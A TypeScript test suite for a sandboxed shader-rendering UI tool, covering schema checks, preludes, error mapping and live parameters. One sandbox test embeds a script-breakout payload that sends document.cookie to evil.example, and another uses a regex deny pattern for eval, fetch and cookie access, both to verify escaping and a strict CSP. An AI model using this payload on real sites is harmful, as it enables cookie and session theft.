import test from "node:test";
import assert from "node:assert/strict";
import vm from "node:vm";
import { GENUI, parseGenUi } from "../lib/genui";
import {
  GLSL_PRELUDE,
  GLSL_PRELUDE_LINES,
  GLSL_TEMPLATE,
  WGSL_PRELUDE,
  WGSL_PRELUDE_LINES,
  WGSL_TEMPLATE,
  glslPrelude,
  wgslPrelude,
  parseShaderMessage,
  resolveUniforms,
  shaderSchema,
} from "../lib/shader/spec";
import { SHADER_CSP, SHADER_RUNTIME_SOURCE, buildShaderDoc, safeJson } from "../lib/shader/doc";
import { callVgpuMcpTool } from "../agent/lib/vgpu-mcp";

test("show_shader is registered, object-rooted, and the agent templates validate", () => {
  assert.ok("show_shader" in GENUI);
  assert.equal((GENUI.show_shader.toJSONSchema() as { type?: string }).type, "object");
  assert.equal(shaderSchema.safeParse({ wgsl: WGSL_TEMPLATE, glsl: GLSL_TEMPLATE }).success, true);
  assert.equal(shaderSchema.safeParse({ wgsl: WGSL_TEMPLATE }).success, true);
  assert.equal(shaderSchema.safeParse({ glsl: GLSL_TEMPLATE, uniforms: { time: false }, aspect: "21:9" }).success, true);
  assert.equal(parseGenUi("show_shader", { ui: "show_shader", rendered: true, spec: { glsl: GLSL_TEMPLATE } }).ok, true);
});

test("schema rejects missing shaders and host-owned declarations", () => {
  const bad = (v: unknown) => shaderSchema.safeParse(v).success;
  assert.equal(bad({}), false, "needs wgsl or glsl");
  assert.equal(bad({ wgsl: "fn main() { return; } // no fs_main here at all" }), false);
  assert.equal(bad({ wgsl: WGSL_TEMPLATE + "\n@vertex fn v() -> @builtin(position) vec4f { return vec4f(); }" }), false);
  assert.equal(bad({ wgsl: "@group(0) @binding(0) var<uniform> x: f32;\n" + WGSL_TEMPLATE }), false);
  assert.equal(bad({ glsl: "#version 300 es\n" + GLSL_TEMPLATE }), false);
  assert.equal(bad({ glsl: "float f() { return 1.0; } float g() { return 2.0; }" }), false, "needs void main");
  assert.equal(bad({ glsl: GLSL_TEMPLATE + " ".repeat(8000) + "x" }), false, "size cap");
  assert.equal(bad({ glsl: GLSL_TEMPLATE, aspect: "9:16" }), false);
});

test("uniform defaults: time and resolution on, pointer opt-in", () => {
  assert.deepEqual(resolveUniforms(), { time: true, resolution: true, mouse: false });
  assert.deepEqual(resolveUniforms({ time: false, mouse: true }), { time: false, resolution: true, mouse: true });
});

test("preludes: line counts used for error mapping match the text", () => {
  assert.equal(WGSL_PRELUDE_LINES, WGSL_PRELUDE.split("\n").length - 1);
  assert.equal(GLSL_PRELUDE_LINES, GLSL_PRELUDE.split("\n").length - 1);
  assert.match(GLSL_PRELUDE, /^#version 300 es\n/, "#version must be the first line");
  assert.match(WGSL_PRELUDE, /fn vs_main/);
});

test("sandbox doc: strict CSP, data-only code, no script breakout, no network references", () => {
  const evil = `${WGSL_TEMPLATE}\n// </script><script>fetch("https://evil.example/?c="+document.cookie)</script><!--`;
  const doc = buildShaderDoc({ wgsl: evil, glsl: GLSL_TEMPLATE, id: "n1", parentOrigin: "https://core.mstrmnd.dev" });
  assert.ok(doc.includes(`content="${SHADER_CSP}"`));
  for (const d of ["default-src 'none'", "connect-src 'none'", "frame-src 'none'", "form-action 'none'", "base-uri 'none'"]) {
    assert.ok(SHADER_CSP.includes(d), d);
  }
  assert.ok(!/img-src (?!'none')/.test(SHADER_CSP));
  // Exactly two <script> elements: the JSON config and the static runtime.
  assert.equal(doc.split("<script").length - 1, 2);
  assert.equal(doc.split("</script>").length - 1, 2);
  assert.ok(!doc.includes("evil.example") || doc.includes("\\u003c/script"), "agent text only appears escaped inside JSON");
  assert.ok(!/(src|href)\s*=\s*["']?https?:/i.test(doc));
  const cfg = JSON.parse(doc.match(/<script type="application\/json" id="cfg">([\s\S]*?)<\/script>/)![1]);
  assert.equal(cfg.wgsl, evil, "round-trips exactly");
  assert.equal(cfg.maxFps, 30);
  assert.equal(cfg.maxDpr, 2);
  assert.equal(cfg.parentOrigin, "https://core.mstrmnd.dev");
  assert.equal(safeJson({ a: "</script><!--\u2028" }).includes("<"), false);
});

test("runtime source is valid JavaScript and never evaluates agent text", () => {
  assert.doesNotThrow(() => new vm.Script(SHADER_RUNTIME_SOURCE));
  assert.ok(!/\beval\s*\(|new Function|importScripts|fetch\(|XMLHttpRequest|WebSocket|localStorage|document\.cookie/.test(SHADER_RUNTIME_SOURCE));
  assert.ok(!SHADER_RUNTIME_SOURCE.includes("</script"));
});

/** Run the real runtime against a stub WebGL2 context that rejects the shader. */
function runWithBrokenGlsl(log: string) {
  const posted: Array<Record<string, unknown>> = [];
  const doc = buildShaderDoc({ glsl: "void main() {\n  fragColor = vec4(colr, 1.0);\n}", id: "t", parentOrigin: "https://x.test" });
  const json = doc.match(/id="cfg">([\s\S]*?)<\/script>/)![1];
  const canvas = {
    width: 0,
    height: 0,
    getBoundingClientRect: () => ({ width: 300, height: 150, left: 0, top: 0 }),
    addEventListener() {},
    getContext: (kind: string) =>
      kind === "webgl2"
        ? {
            VERTEX_SHADER: 1, FRAGMENT_SHADER: 2, COMPILE_STATUS: 3,
            createShader: () => ({}), shaderSource() {}, compileShader() {},
            getShaderParameter: () => false, getShaderInfoLog: () => log,
          }
        : null,
  };
  const ctx = {
    document: { getElementById: (id: string) => (id === "cfg" ? { textContent: json } : canvas), addEventListener() {}, hidden: false },
    window: { devicePixelRatio: 3, addEventListener() {} },
    navigator: {},
    parent: { postMessage: (m: Record<string, unknown>) => posted.push(m) },
    performance: { now: () => 0 },
    requestAnimationFrame: () => 1,
    cancelAnimationFrame() {},
    ResizeObserver: undefined,
  };
  vm.runInNewContext(SHADER_RUNTIME_SOURCE, ctx);
  return new Promise<Array<Record<string, unknown>>>((resolve) => setTimeout(() => resolve(posted), 20));
}

test("runtime: a GLSL compile error is reported with lines relative to the agent's code", async () => {
  const lines = GLSL_PRELUDE_LINES + 2; // error on line 2 of the agent's code
  const posted = await runWithBrokenGlsl(`ERROR: 0:${lines}: 'colr' : undeclared identifier\nERROR: 0:${lines}: 'assign' : cannot convert`);
  assert.equal(posted.length, 1);
  const m = parseShaderMessage(posted[0], "t");
  assert.ok(m && m.type === "error");
  assert.equal(m.kind, "compile");
  assert.equal(m.backend, "webgl2");
  assert.equal(m.errors[0].line, 2);
  assert.match(m.errors[0].message, /undeclared identifier/);
});

test("runtime: a WGSL-only shader with no WebGPU reports 'unsupported', not a crash", async () => {
  const posted: Array<Record<string, unknown>> = [];
  const doc = buildShaderDoc({ wgsl: WGSL_TEMPLATE, id: "w", parentOrigin: "https://x.test" });
  const json = doc.match(/id="cfg">([\s\S]*?)<\/script>/)![1];
  vm.runInNewContext(SHADER_RUNTIME_SOURCE, {
    document: { getElementById: (id: string) => (id === "cfg" ? { textContent: json } : { addEventListener() {}, getBoundingClientRect: () => ({}) }), addEventListener() {}, hidden: false },
    window: { addEventListener() {} },
    navigator: {},
    parent: { postMessage: (m: Record<string, unknown>) => posted.push(m) },
    performance: { now: () => 0 },
    requestAnimationFrame: () => 1,
    cancelAnimationFrame() {},
  });
  await new Promise((r) => setTimeout(r, 20));
  const m = parseShaderMessage(posted[0], "w");
  assert.ok(m && m.type === "error");
  assert.equal(m.kind, "unsupported");
  assert.match(m.errors[0].message, /GLSL version/);
});

test("host validates iframe messages: wrong id, wrong source, junk and oversize are dropped or clamped", () => {
  assert.equal(parseShaderMessage({ source: "mstrmnd-shader", id: "a", type: "ready", backend: "webgpu" }, "b"), null);
  assert.equal(parseShaderMessage({ source: "other", id: "a", type: "ready", backend: "webgpu" }, "a"), null);
  assert.equal(parseShaderMessage({ source: "mstrmnd-shader", id: "a", type: "ready", backend: "x" }, "a"), null);
  assert.equal(parseShaderMessage("ready", "a"), null);
  assert.deepEqual(parseShaderMessage({ source: "mstrmnd-shader", id: "a", type: "ready", backend: "webgl2" }, "a"), { type: "ready", backend: "webgl2" });
  const big = parseShaderMessage(
    { source: "mstrmnd-shader", id: "a", type: "error", kind: "compile", backend: "webgpu", errors: Array.from({ length: 50 }, () => ({ line: 3.7, message: "x".repeat(5000) })) },
    "a",
  );
  assert.ok(big && big.type === "error");
  assert.equal(big.errors.length, 8);
  assert.equal(big.errors[0].message.length, 600);
  assert.equal(big.errors[0].line, 3);
});

test("vgpu adapter: `read` returns the file text, not just its metadata", async () => {
  const realFetch = globalThis.fetch;
  globalThis.fetch = (async () =>
    new Response(
      JSON.stringify({
        jsonrpc: "2.0",
        id: 1,
        result: {
          content: [{ type: "text", text: "@fragment\nfn fs_main() {}" }],
          structuredContent: { operation: "read", id: "gradient", path: "shader.wgsl", size: 25 },
        },
      }),
      { headers: { "content-type": "application/json" } },
    )) as typeof fetch;
  try {
    const out = (await callVgpuMcpTool("examples", { operation: "read", id: "gradient", path: "shader.wgsl" })) as Record<string, unknown>;
    assert.equal(out.content, "@fragment\nfn fs_main() {}");
    assert.equal(out.path, "shader.wgsl");
  } finally {
    globalThis.fetch = realFetch;
  }
});

/* ------------------------------------------------------------ live params */

const PARAMS = [
  { key: "speed", label: "Speed", min: 0, max: 3, step: 0.05, value: 1 },
  { key: "warp", min: 0, max: 2, value: 0.5 },
];

test("params: schema accepts declared knobs and rejects reserved, duplicate and out-of-range ones", () => {
  const base = { title: "t", glsl: GLSL_TEMPLATE };
  assert.equal(shaderSchema.safeParse({ ...base, params: PARAMS }).success, true);
  assert.equal(shaderSchema.safeParse({ ...base, params: [{ key: "time", min: 0, max: 1, value: 0 }] }).success, false, "reserved name");
  assert.equal(shaderSchema.safeParse({ ...base, params: [PARAMS[0], PARAMS[0]] }).success, false, "duplicate key");
  assert.equal(shaderSchema.safeParse({ ...base, params: [{ key: "Speed", min: 0, max: 1, value: 0 }] }).success, false, "lowercase only");
  assert.equal(shaderSchema.safeParse({ ...base, params: [{ key: "a", min: 1, max: 0, value: 0 }] }).success, false, "max > min");
  assert.equal(shaderSchema.safeParse({ ...base, params: [{ key: "a", min: 0, max: 1, value: 5 }] }).success, false, "value in range");
  assert.equal(shaderSchema.safeParse({ ...base, params: Array.from({ length: 9 }, (_, i) => ({ key: `p${i}`, min: 0, max: 1, value: 0 })) }).success, false, "max 8");
});

test("params: preludes append named fields after the built-ins without moving them", () => {
  const w = wgslPrelude(["speed", "warp"]);
  assert.match(w, /mouse: vec2f,\n  speed: f32,\n  warp: f32,\n};/);
  assert.equal(wgslPrelude(), WGSL_PRELUDE, "no params leaves the prelude byte-identical (the hero shader depends on it)");
  const g = glslPrelude(["speed", "warp"]);
  assert.match(g, /uniform vec2 u_mouse;\nuniform float u_speed;\nuniform float u_warp;\nin vec2 v_uv;/);
  assert.equal(glslPrelude(), GLSL_PRELUDE);
});

test("params: the doc embeds names, ranges and defaults, and error lines account for the longer prelude", () => {
  const doc = buildShaderDoc({ glsl: GLSL_TEMPLATE, wgsl: WGSL_TEMPLATE, params: PARAMS, id: "p", parentOrigin: "https://x.test" });
  const cfg = JSON.parse(doc.match(/id="cfg">([\s\S]*?)<\/script>/)![1]);
  assert.deepEqual(cfg.params, [
    { key: "speed", min: 0, max: 3, value: 1 },
    { key: "warp", min: 0, max: 2, value: 0.5 },
  ]);
  assert.equal(cfg.glslPreludeLines, GLSL_PRELUDE_LINES + 2);
  assert.equal(cfg.wgslPreludeLines, WGSL_PRELUDE_LINES + 2);
});

test("runtime: params reach the GPU as uniforms, update live, and are clamped to the declared range", async () => {
  const doc = buildShaderDoc({ glsl: GLSL_TEMPLATE, params: PARAMS, id: "lp", parentOrigin: "https://x.test" });
  const json = doc.match(/id="cfg">([\s\S]*?)<\/script>/)![1];
  const set: Array<[string, number]> = [];
  const handlers: Record<string, (e: unknown) => void> = {};
  const gl = new Proxy(
    {
      VERTEX_SHADER: 1, FRAGMENT_SHADER: 2, COMPILE_STATUS: 3, LINK_STATUS: 4, ARRAY_BUFFER: 5, STATIC_DRAW: 6, FLOAT: 7, TRIANGLES: 8,
      getShaderParameter: () => true,
      getProgramParameter: () => true,
      getUniformLocation: (_p: unknown, name: string) => ({ name }),
      uniform1f: (loc: { name: string }, v: number) => set.push([loc.name, v]),
    } as Record<string, unknown>,
    { get: (t, k: string) => (k in t ? t[k] : () => ({})) },
  );
  const canvas = { width: 0, height: 0, getBoundingClientRect: () => ({ width: 300, height: 150, left: 0, top: 0 }), addEventListener() {}, getContext: (k: string) => (k === "webgl2" ? gl : null) };
  vm.runInNewContext(SHADER_RUNTIME_SOURCE, {
    document: { getElementById: (id: string) => (id === "cfg" ? { textContent: json } : canvas), addEventListener() {}, hidden: false },
    window: { devicePixelRatio: 1, addEventListener: (n: string, f: (e: unknown) => void) => (handlers[n] = f) },
    navigator: {},
    parent: { postMessage() {} },
    performance: { now: () => 0 },
    requestAnimationFrame: () => 1,
    cancelAnimationFrame() {},
    ResizeObserver: undefined,
  });
  await new Promise((r) => setTimeout(r, 20));
  assert.deepEqual(set.slice(-2), [["u_speed", 1], ["u_warp", 0.5]], "defaults on the first frame");
  set.length = 0;
  handlers.message({ data: { source: "mstrmnd-shader-host", id: "lp", cmd: "params", values: { speed: 2.5, warp: 99, nope: 1 } } });
  assert.deepEqual(set.slice(-2), [["u_speed", 2.5], ["u_warp", 2]], "live update, clamped to max");
  set.length = 0;
  handlers.message({ data: { source: "mstrmnd-shader-host", id: "someone-else", cmd: "params", values: { speed: 0 } } });
  assert.equal(set.length, 0, "other ids are ignored");
});
